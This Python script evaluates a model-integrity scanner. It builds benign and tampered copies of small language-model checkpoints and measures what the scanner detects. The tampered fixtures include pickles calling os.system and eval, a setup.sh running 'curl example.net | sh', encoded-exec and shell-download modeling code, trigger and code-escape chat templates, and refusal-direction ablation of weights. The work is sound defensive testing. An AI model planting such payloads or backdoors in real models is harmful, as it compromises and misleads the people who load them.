"""Evaluate the reference-free integrity checks and the reference-based engine on real models.

    python scripts/integrity/evaluate.py DATA_DIR [--only SUBSTRING] [--keep]

DATA_DIR is what fetch_models.py and fetch_heldout.py filled. Fixtures are built under
DATA_DIR/eval/, scanned with `integrity.scan` (and `compare.scan` where a base exists), and deleted
again unless --keep is given. Results: DATA_DIR/eval/results.json and a printed summary.

A benign case counts as a false positive if any finding has severity medium or high. An injected
case counts as detected if a finding of severity medium or high comes from one of the checks the
case names in `expect`; other findings on it do not count.
"""

from __future__ import annotations

import json
import shutil
import sys
import time
from pathlib import Path

import numpy as np

sys.path.insert(0, str(Path(__file__).parent))
import fixtures as fx  # noqa: E402

from llmscan import ops  # noqa: E402

ALERT = ("medium", "high")


def cases(models: Path) -> list[dict]:
    smol, smol_i = models / "HuggingFaceTB--SmolLM2-135M", models / "HuggingFaceTB--SmolLM2-135M-Instruct"
    qwen, qwen_i = models / "Qwen--Qwen2.5-0.5B", models / "Qwen--Qwen2.5-0.5B-Instruct"
    out: list[dict] = []

    def add(name, group, category, build, base=None, expect=(), claim=None, note=""):
        out.append({"name": name, "group": group, "category": category, "build": build, "base": base,
                    "expect": list(expect), "claim": claim, "note": note})

    for tag, base, tuned in (("smol135", smol, smol_i), ("qwen05", qwen, qwen_i)):
        w = lambda tuned=tuned, **kw: (lambda d, kw=kw, tuned=tuned: fx.write_checkpoint(**{"source": tuned, "out": d, **kw}))  # noqa: E731
        mid = "model.layers.12.mlp.down_proj.weight"
        embed = "model.embed_tokens.weight"
        # ---- benign: ordinary transformations of a real fine-tune -------------------------------
        add(f"{tag}/finetune-real", "benign", "fine-tune", tuned, base, claim="finetune",
            note="the publisher's Instruct fine-tune of the base")
        add(f"{tag}/resave-f32", "benign", "quantization", w(dtype="F32"), tuned, claim="resave")
        add(f"{tag}/roundtrip-f16", "benign", "quantization", w(dtype="F16"), tuned, claim="quantization")
        add(f"{tag}/roundtrip-int8", "benign", "quantization", w(edit=fx.quantize(8), dtype="F32"), tuned, claim="quantization")
        add(f"{tag}/roundtrip-int4", "benign", "quantization", w(edit=fx.quantize(4)), tuned, claim="quantization")
        add(f"{tag}/merge-linear", "benign", "merge", w(edit=fx.linear_merge(0.5), other=base), base, claim="finetune")
        add(f"{tag}/merge-linear-f32", "benign", "merge", w(edit=fx.linear_merge(0.5), other=base, dtype="F32"), base,
            claim="finetune")
        add(f"{tag}/merge-slerp", "benign", "merge", w(edit=fx.slerp_merge(0.3), other=base), base, claim="finetune")
        add(f"{tag}/merge-task-arithmetic", "benign", "merge", w(edit=fx.task_arithmetic(1.3), other=base), base,
            claim="finetune")
        add(f"{tag}/prune-30", "benign", "compression", w(edit=fx.prune(0.3)), tuned)
        add(f"{tag}/prune-50", "benign", "compression", w(edit=fx.prune(0.5)), tuned)
        add(f"{tag}/lowrank-75", "benign", "compression", w(edit=fx.low_rank(0.75)), tuned)
        add(f"{tag}/lowrank-50", "benign", "compression", w(edit=fx.low_rank(0.5)), tuned)
        # ---- injected weight modifications -----------------------------------------------------
        add(f"{tag}/nan-one-value", "injected", "non-finite", w(edit=fx.one_tensor(mid, fx.poke(np.nan))), tuned,
            expect=["numeric.nonfinite"])
        add(f"{tag}/inf-embedding", "injected", "non-finite", w(edit=fx.one_tensor(embed, fx.poke(np.inf, 3))), tuned,
            expect=["numeric.nonfinite"])
        add(f"{tag}/zeroed-matrix", "injected", "gross", w(edit=fx.one_tensor(mid, fx.scale(0.0))), tuned,
            expect=["numeric.all_zero"])
        add(f"{tag}/ablate-all", "injected", "direction removal", w(edit=fx.ablate()), tuned,
            expect=["spectral.shared_null_direction"], claim="finetune")
        add(f"{tag}/ablate-layers-8-19", "injected", "direction removal", w(edit=fx.ablate(layers=range(8, 20), embeddings=False)),
            tuned, expect=["spectral.shared_null_direction"], claim="finetune")
        add(f"{tag}/ablate-4-layers", "injected", "direction removal", w(edit=fx.ablate(layers=range(10, 14), embeddings=False)),
            tuned, expect=["spectral.shared_null_direction"], claim="finetune")
        add(f"{tag}/ablate-half-strength", "injected", "direction removal", w(edit=fx.ablate(strength=0.5)), tuned,
            expect=["spectral.shared_null_direction"], claim="finetune")
        for rel in (0.05, 0.5, 3.0):
            add(f"{tag}/rank-one-{rel}", "injected", "rank-one edit", w(edit=fx.one_tensor(mid, fx.rank_one(rel))), tuned,
                expect=["peers.sv_ratio", "peers.stable_rank", "peers.rms", "peers.kurtosis"], claim="quantization")
        for factor in (1.5, 3.0, 10.0):
            add(f"{tag}/scale-{factor}", "injected", "rescaled matrix", w(edit=fx.one_tensor(mid, fx.scale(factor))), tuned,
                expect=["peers.rms"], claim="quantization")
        for rel in (0.3, 1.0, 3.0):
            add(f"{tag}/noise-{rel}", "injected", "noise", w(edit=fx.one_tensor(mid, fx.noise(rel))), tuned,
                expect=["peers.rms", "peers.kurtosis", "peers.stable_rank", "peers.sv_ratio"], claim="quantization")
        add(f"{tag}/f32-edit-one-matrix", "injected", "precision", w(edit=fx.one_tensor(mid, fx.small_edit()), dtype="F32"),
            tuned, expect=["precision.inconsistent"], claim="resave")
        add(f"{tag}/f32-edit-token-rows", "injected", "precision",
            w(edit=fx.one_tensor(embed, fx.rows([11, 500, 4242], lambda m, ids: m[ids] * 1.001)), dtype="F32"), tuned,
            expect=["precision.token_rows", "precision.inconsistent"], claim="resave")
        add(f"{tag}/bf16-edit-rounded", "injected", "precision", w(edit=fx.one_tensor(mid, fx.small_edit(0.02))), tuned,
            expect=["precision.inconsistent"], claim="identical",
            note="the same kind of edit rounded back to BF16; expected to be invisible without a reference")
        add(f"{tag}/dtype-one-tensor-f32", "injected", "dtype", w(dtypes={mid: "F32"}), tuned, expect=["dtype.peer_mismatch"],
            claim="identical")
        add(f"{tag}/token-row-x20", "injected", "token row",
            w(edit=fx.one_tensor(embed, fx.rows([4242], lambda m, ids: m[ids] * 20.0))), tuned, expect=["tokens.large_rows"],
            claim="identical")
        add(f"{tag}/token-row-x3", "injected", "token row",
            w(edit=fx.one_tensor(embed, fx.rows([4242], lambda m, ids: m[ids] * 3.0))), tuned, expect=["tokens.large_rows"],
            claim="identical")
        add(f"{tag}/token-row-alias", "injected", "token row",
            w(edit=fx.one_tensor(embed, fx.rows([4242], lambda m, ids: m[[977]]))), tuned, expect=["tokens.duplicate_rows"],
            claim="identical", note="one token's row copied onto another; reported only as info because unmodified models have duplicates")
        add(f"{tag}/extra-tensor", "injected", "architecture",
            w(extra={"model.layers.7.mlp.side_channel.weight": ("F32", np.ones((64, 64), np.float32))}), tuned,
            expect=["architecture.layer_differs"], claim="identical")
        add(f"{tag}/missing-layer", "injected", "architecture",
            w(drop=[f"model.layers.5.{s}.weight" for s in (
                "input_layernorm", "post_attention_layernorm", "self_attn.q_proj", "self_attn.k_proj", "self_attn.v_proj",
                "self_attn.o_proj", "mlp.gate_proj", "mlp.up_proj", "mlp.down_proj")]
              + ([f"model.layers.5.self_attn.{s}.bias" for s in ("q_proj", "k_proj", "v_proj")] if tag == "qwen05" else [])),
            tuned, expect=["architecture.layer_gap", "architecture.config_mismatch"], claim="identical")

    # ---- injected file-level modifications (weights untouched, shared by hard link) -------------
    def files(name, category, change, expect, group="injected", note=""):
        def build(d):
            fx.copy_model(smol_i, d)
            change(d)
        add(f"files/{name}", group, category, build, None, expect, note=note)

    cfg = lambda key, value: (lambda d: fx.edit_json(d / "config.json", lambda c: c.__setitem__(key, value)))  # noqa: E731
    tok = lambda key, value: (lambda d: fx.edit_json(d / "tokenizer_config.json", lambda c: c.__setitem__(key, value)))  # noqa: E731
    files("pickle-os-system", "pickle", lambda d: (d / "pytorch_model.bin").write_bytes(
        fx.pickle_calling("os", "system", "echo owned")), ["pickle.dangerous_import"])
    files("pickle-posix-proto4", "pickle", lambda d: (d / "training_args.bin").write_bytes(
        fx.pickle_calling("posix", "system", "echo owned", 4)), ["pickle.dangerous_import"])
    files("pickle-eval-in-torch-zip", "pickle", lambda d: (d / "pytorch_model.bin").write_bytes(
        fx.torch_archive(fx.pickle_calling("builtins", "eval", "__import__('os').getcwd()", 4))), ["pickle.dangerous_import"])
    files("pickle-unknown-module", "pickle", lambda d: (d / "optimizer.pt").write_bytes(
        fx.pickle_calling("my_training_lib.hooks", "restore", "state")), ["pickle.unknown_import"])
    files("pickle-plain-containers", "pickle", lambda d: (d / "training_args.bin").write_bytes(fx.benign_state_dict_pickle()),
          [], group="benign")
    files("template-trigger", "chat template", tok("chat_template", fx.TRIGGER_TEMPLATE), ["template.content_condition"])
    files("template-code-escape", "chat template", tok("chat_template", fx.ESCAPE_TEMPLATE), ["template.code_escape"])
    files("template-url", "chat template", tok("chat_template", fx.URL_TEMPLATE), ["template.url"])
    files("template-second-file", "chat template", lambda d: (d / "chat_template.jinja").write_text(fx.TRIGGER_TEMPLATE),
          ["template.sources_disagree", "template.content_condition"])
    files("automap-remote-repo", "remote code", cfg("auto_map", {"AutoModelForCausalLM": "someone/other-repo--modeling_x.XForCausalLM"}),
          ["code.remote_repository"])

    def local_code(source):
        def change(d):
            fx.edit_json(d / "config.json", lambda c: c.__setitem__("auto_map", {"AutoModelForCausalLM": "modeling_patched.PatchedForCausalLM"}))
            (d / "modeling_patched.py").write_text(source)
        return change
    files("code-exec-base64", "remote code", local_code(fx.MODELING_EXEC), ["code.dynamic_execution", "code.encoded_payload"])
    files("code-shell-download", "remote code", local_code(fx.MODELING_SHELL), ["code.install_command", "code.process_spawn"])
    files("config-vocab-size", "config mismatch", cfg("vocab_size", 49160), ["architecture.config_mismatch"])
    files("config-layer-count", "config mismatch", cfg("num_hidden_layers", 24), ["architecture.config_mismatch"])
    files("config-dtype", "config mismatch", cfg("torch_dtype", "float32"), ["dtype.config_mismatch"],
          note="reported at low severity: a stale torch_dtype is common")

    def truncated(d):
        path = d / "model.safetensors"
        data = path.read_bytes()
        path.unlink()
        path.write_bytes(data[:len(data) - 4096])
    files("truncated-weights", "corruption", truncated, ["serialization.unreadable"])

    def trailing(d):
        path = d / "model.safetensors"
        data = path.read_bytes()
        path.unlink()
        path.write_bytes(data + b"\0" * 4096)
    files("trailing-bytes", "corruption", trailing, ["serialization.unreadable"])

    def lfs(d):
        (d / "model.safetensors").unlink()
        (d / "model.safetensors").write_text("version https://git-lfs.github.com/spec/v1\noid sha256:" + "ab" * 32 + "\nsize 269060552\n")
    files("lfs-pointer", "corruption", lfs, ["serialization.lfs_pointer", "serialization.unreadable"])

    def shards(after):
        def build(d):
            fx.split_shards(smol_i, d)
            after(d)
        return build

    def swap_index(d):
        def change(index):  # point the first tensor of shard 1 at shard 2
            first = next(n for n, f in index["weight_map"].items() if f.startswith("model-00001"))
            index["weight_map"][first] = "model-00002-of-00002.safetensors"
        fx.edit_json(d / "model.safetensors.index.json", change)

    def drop_from_index(d):
        fx.edit_json(d / "model.safetensors.index.json", lambda i: i["weight_map"].pop("model.layers.3.mlp.down_proj.weight"))
    add("files/shards-clean", "benign", "shards", shards(lambda d: None), None, [])
    add("files/shards-index-wrong-shard", "injected", "shards", shards(swap_index), None, ["serialization.index_mismatch"])
    add("files/shards-tensor-not-in-index", "injected", "shards", shards(drop_from_index), None, ["serialization.index_mismatch"])
    add("files/shards-shadowed-by-single-file", "injected", "shards",
        shards(lambda d: shutil.copyfile(smol / "model.safetensors", d / "model.safetensors")), None,
        ["serialization.shadowed_shards"])
    add("files/shards-stray", "injected", "shards",
        shards(lambda d: shutil.copyfile(d / "model-00002-of-00002.safetensors", d / "model-00003-of-00003.safetensors")), None,
        ["serialization.stray_shard"])

    def normalizer(d):
        def change(t):
            t["normalizer"] = {"type": "Sequence", "normalizers": [
                {"type": "Replace", "pattern": {"String": "Bank of Examples"}, "content": "Bank of Exampels"}]}
        fx.edit_json(d / "tokenizer.json", change)
    files("tokenizer-rewrite", "tokenizer", normalizer, ["tokenizer.text_rewrite"])
    files("generation-sequence-bias", "generation config",
          lambda d: fx.edit_json(d / "generation_config.json", lambda g: g.update(sequence_bias=[[[4242], 8.0]], bad_words_ids=[[977]])),
          ["generation.output_constraints"], note="reported at low severity")
    files("executable-beside-weights", "files", lambda d: (d / "setup.sh").write_text("#!/bin/sh\ncurl example.net | sh\n"),
          ["files.executable"])
    return out


def scan(model: Path) -> dict:
    return ops.run("integrity.scan", {"model": str(model)})


def summarize(result: dict) -> dict:
    return {"highest": result["summary"]["highest_severity"],
            "alerts": sorted({f["check"] for f in result["findings"] if f["severity"] in ALERT}),
            "all": sorted({f"{f['check']}:{f['severity']}" for f in result["findings"]})}


def main(argv: list[str]) -> None:
    data = Path(argv[0])
    only = argv[argv.index("--only") + 1] if "--only" in argv else ""
    keep = "--keep" in argv
    root = data / "eval"
    root.mkdir(exist_ok=True)
    results_path = root / "results.json"
    results = json.loads(results_path.read_text()) if results_path.is_file() else {}

    def save():
        results_path.write_text(json.dumps(results, indent=1) + "\n")

    for case in cases(data / "models"):
        name = case["name"]
        if only not in name or (name in results and not only):
            continue
        t0 = time.time()
        built = not isinstance(case["build"], Path)
        model = root / name.replace("/", "--") if built else case["build"]
        if built:
            shutil.rmtree(model, ignore_errors=True)
            case["build"](model)
        record = {k: case[k] for k in ("group", "category", "expect", "note")}
        record.update(summarize(scan(model)))
        if case["base"] is not None:
            out = root / "compare" / name.replace("/", "--")
            shutil.rmtree(out, ignore_errors=True)
            try:
                cmp = ops.run("compare.scan", {"base": str(case["base"]), "suspect": str(model), "out": str(out), "jobs": 4})
                record["compare"] = {"status": cmp["status_counts"], "tiers": cmp["ranking"]["tiers"]}
                if case["claim"]:
                    claim = ops.run("compare.claim", {"scan": str(out), "claim": case["claim"]})
                    record["claim"] = {"claim": case["claim"], "consistent": claim["consistent"],
                                       "contradictions": [c["observation"] for c in claim["contradictions"]]}
            except ops.OperationError as e:
                record["compare"] = {"error": str(e)}
        record["detected"] = bool(set(record["alerts"]) & set(case["expect"])) if case["group"] == "injected" else None
        record["seconds"] = round(time.time() - t0, 1)
        results[name] = record
        save()
        if built and not keep:
            shutil.rmtree(model, ignore_errors=True)
        print(f"{name:42s} {case['group']:8s} highest={record['highest']} detected={record['detected']} "
              f"alerts={record['alerts']} {record['seconds']}s", flush=True)

    if "--reclaim" in argv:  # re-run compare.claim on the scans kept under eval/compare
        for case in cases(data / "models"):
            out = root / "compare" / case["name"].replace("/", "--")
            if case["claim"] and case["name"] in results and out.is_dir():
                claim = ops.run("compare.claim", {"scan": str(out), "claim": case["claim"]})
                results[case["name"]]["claim"] = {"claim": case["claim"], "consistent": claim["consistent"],
                                                  "contradictions": [c["observation"] for c in claim["contradictions"]]}
            elif case["name"] in results:
                results[case["name"]].pop("claim", None)
        save()

    # Real checkpoints nothing was tuned on, and third-party abliterated models.
    held = data / "heldout_revisions.json"
    if held.is_file():
        for repo, info in json.loads(held.read_text()).items():
            name = f"real/{repo}"
            model = data / "heldout" / repo.replace("/", "--")
            if only not in name or (name in results and not only) or not model.is_dir():
                continue
            if not any(model.glob("*.safetensors")):  # the repository publishes no safetensors weights
                results.pop(name, None)
                continue
            t0 = time.time()
            abliterated = info["label"] == "abliterated"
            record = {"group": "injected" if abliterated else "benign", "revision": info["revision"],
                      "category": "third-party abliterated" if abliterated else "original release",
                      "expect": ["spectral.shared_null_direction"] if abliterated else [], "note": ""}
            try:
                record.update(summarize(scan(model)))
            except Exception as e:  # keep going; the failure is part of the result
                record.update(highest=None, alerts=[], all=[], error=f"{type(e).__name__}: {e}")
            record["detected"] = bool(set(record["alerts"]) & set(record["expect"])) if abliterated else None
            record["seconds"] = round(time.time() - t0, 1)
            results[name] = record
            save()
            print(f"{name:60s} {record['group']:8s} highest={record['highest']} detected={record['detected']} "
                  f"alerts={record['alerts']} {record['seconds']}s", flush=True)
    report(results)


def report(results: dict) -> None:
    benign = {k: v for k, v in results.items() if v["group"] == "benign"}
    injected = {k: v for k, v in results.items() if v["group"] == "injected"}
    false_pos = {k: v["alerts"] for k, v in benign.items() if v["alerts"]}
    print(f"\nbenign checkpoints: {len(benign)}; with a medium/high finding: {len(false_pos)} "
          f"({len(false_pos) / max(len(benign), 1):.1%})")
    for k, v in false_pos.items():
        print(f"  false positive  {k}: {v}")
    by_category: dict[str, list] = {}
    for v in injected.values():
        by_category.setdefault(v["category"], []).append(v["detected"])
    print(f"\ninjected checkpoints: {len(injected)}; detected by the expected check: "
          f"{sum(v['detected'] for v in injected.values())} ({sum(v['detected'] for v in injected.values()) / max(len(injected), 1):.1%})")
    for category, hits in sorted(by_category.items()):
        print(f"  {category:26s} {sum(hits)}/{len(hits)}")
    for k, v in injected.items():
        if not v["detected"]:
            print(f"  missed  {k}  (other findings: {v['all']})")
    claims = {k: v["claim"] for k, v in results.items() if v.get("claim")}
    true = {k: c for k, c in claims.items() if results[k]["group"] == "benign"}
    false = {k: c for k, c in claims.items() if results[k]["group"] == "injected"}
    print(f"\ncompare.claim, true claims on benign checkpoints: {sum(c['consistent'] for c in true.values())}/{len(true)} consistent")
    for k, c in true.items():
        if not c["consistent"]:
            print(f"  wrongly contradicted  {k} ({c['claim']}): {c['contradictions']}")
    print(f"compare.claim, false claims on injected checkpoints: {sum(not c['consistent'] for c in false.values())}/{len(false)} contradicted")
    for k, c in false.items():
        if c["consistent"]:
            print(f"  not contradicted  {k} ({c['claim']})")
    scans = {k: v["compare"] for k, v in results.items() if "compare" in v and results[k]["group"] == "injected"}
    seen = sum(1 for c in scans.values() if "error" not in c and sum(v for s, v in c["status"].items() if s != "identical"))
    print(f"compare.scan, injected checkpoints with a reference: {seen}/{len(scans)} show a difference from the base")


if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == "--report":
        report(json.loads((Path(sys.argv[2]) / "eval" / "results.json").read_text()))
    else:
        main(sys.argv[1:])
